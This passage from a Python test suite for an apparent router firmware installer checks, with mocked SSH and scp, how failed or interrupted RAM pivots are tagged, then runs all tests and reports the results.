                    side_effect=lambda host, local, remote: ssh.seen["scp"].append(remote)),
                mock.patch.object(revert.install, "expected_volume",
                                  return_value=(b"x" * 4096, md5)),
                mock.patch.object(revert.time, "sleep", return_value=None),
            ]
            if kwargs.get("discover") is not None:
                patches.append(mock.patch.object(
                    revert.install, "wait_and_discover",
                    side_effect=kwargs["discover"]))
            for patch in patches:
                patch.start()
            try:
                revert.pivot_to_ram("router.test", image.name, "unused.itb", iface)
            except Exception as exc:                       # noqa: BLE001 - the point
                return exc
            finally:
                for patch in reversed(patches):
                    patch.stop()
        return None

    # Device 9 on ubi_kernel after a pivot is only ours if it carries this
    # image: a different md5 is either another program's device or a read-back
    # from another release, and detaching it is not ours to do.
    error = run(job_state="status=done pid=1 active=0 lock=0",
                attached="ubi0 10\nubi9 9\n", poll="done",
                stale_md5="deadbeefdeadbeefdeadbeefdeadbeef")
    check("a stale device 9 holding another image is refused",
          isinstance(error, revert.restore.RestoreError)
          and "cannot be shown to be" in str(error), str(error))

    error = run(job_state="status=fail:1 pid= active=0 lock=1")
    check("a failed prior pivot is tagged as an unconfirmed write",
          getattr(error, "pivot_stage", None) == "write-unconfirmed",
          getattr(error, "pivot_stage", "missing"))

    # The pivot script's EXIT trap removes the lock on a normal failed exit, so
    # this -- not the lock=1 variant above -- is the state real hardware leaves
    # behind. It also isolates the "any status means a write was issued" term.
    error = run(launch="start-stop-daemon: not found")
    check("a launcher that refuses outright is not called a write",
          getattr(error, "pivot_stage", None) == "not-written",
          f"{getattr(error, 'pivot_stage', 'missing')}: {error}")

    error = run(launch="timed out after 120s", launch_rc=124)
    check("a timed-out launcher stays an unconfirmed write",
          getattr(error, "pivot_stage", None) == "write-unconfirmed",
          f"{getattr(error, 'pivot_stage', 'missing')}: {error}")

    for label, kwargs in (
            ("timed-out", {"job_state": "timed out after 120s", "job_state_rc": 124}),
            ("malformed", {"job_state": "garbage", "job_state_rc": 0})):
        error = run(**kwargs)
        check(f"a {label} pivot-state read stops before any upload or launcher",
              isinstance(error, revert.restore.RestoreError)
              and "could not read pivot state" in str(error)
              and run.seen["scp"] == []
              and not [c for c in run.seen["commands"]
                       if c.startswith("start-stop-daemon -S -b -x /tmp/pv.sh")],
              f"{error}: {run.seen}")

    error = run(job_state="status=fail:1 pid=1234 active=0 lock=0")
    check("a failed pivot that cleaned its lock up is still an unconfirmed write",
          getattr(error, "pivot_stage", None) == "write-unconfirmed",
          getattr(error, "pivot_stage", "missing"))

    error = run()
    check("a write that dies mid-flight is tagged write-unconfirmed",
          getattr(error, "pivot_stage", None) == "write-unconfirmed",
          f"{getattr(error, 'pivot_stage', 'missing')}: {error}")

    error = run(iface="eth0", poll="done",
                discover=revert.install.Abort("nothing appeared on eth0"))
    check("a failure after the write verified is tagged rebooted",
          getattr(error, "pivot_stage", None) == "rebooted",
          f"{getattr(error, 'pivot_stage', 'missing')}: {error}")


def main():
    t0 = time.time()
    test_profiles()
    test_simple_installer_cli()
    test_firstboot_configuration()
    test_restore_guards()
    test_resume_manifest_and_flash_guards()
    test_rediscovery()
    test_router_gateway()
    test_atomic_writer_scripts()
    test_stager()
    test_ubi()
    test_ubi_live_hazards()
    test_readback_match()
    test_real_artifact()
    test_parsers()
    test_protocol()
    test_http_flow()
    test_facts_commands()
    test_pull_fallback()
    test_installer_preflight()
    test_v17_names()
    test_v2_names()
    test_v17_nand_support()
    test_release_selection()
    test_release_entrypoints()
    test_release_integrity()
    test_tagged_revert_cache()
    test_stock_image()
    test_expected_volume()
    test_install_failure_hint()
    test_log_sink_failure()
    test_root_shell_marker_is_best_effort()
    test_boot_env_gate()
    test_dtbread()
    test_updater()
    test_updater_in_place()
    test_older_release_nand_gate()
    test_updater_key_auth()
    test_default_routes_fail_closed()
    test_update_verification()
    test_ubi9_reservation()
    test_pivot_advice()
    test_revert_pivot_guards()
    test_kernel_volume_id()
    test_read_back_kernel()
    test_pivot_stage_tagging()
    test_gui_runner()
    test_gui_strings()
    test_gui_server()
    test_channel()
    print(f"\n{len(PASS)} passed, {len(FAIL)} failed, {len(SKIP)} skipped "
          f"in {time.time() - t0:.1f}s")
    if FAIL:
        print("failed: " + ", ".join(FAIL))
    return 1 if FAIL else 0


if __name__ == "__main__":
    sys.exit(main())
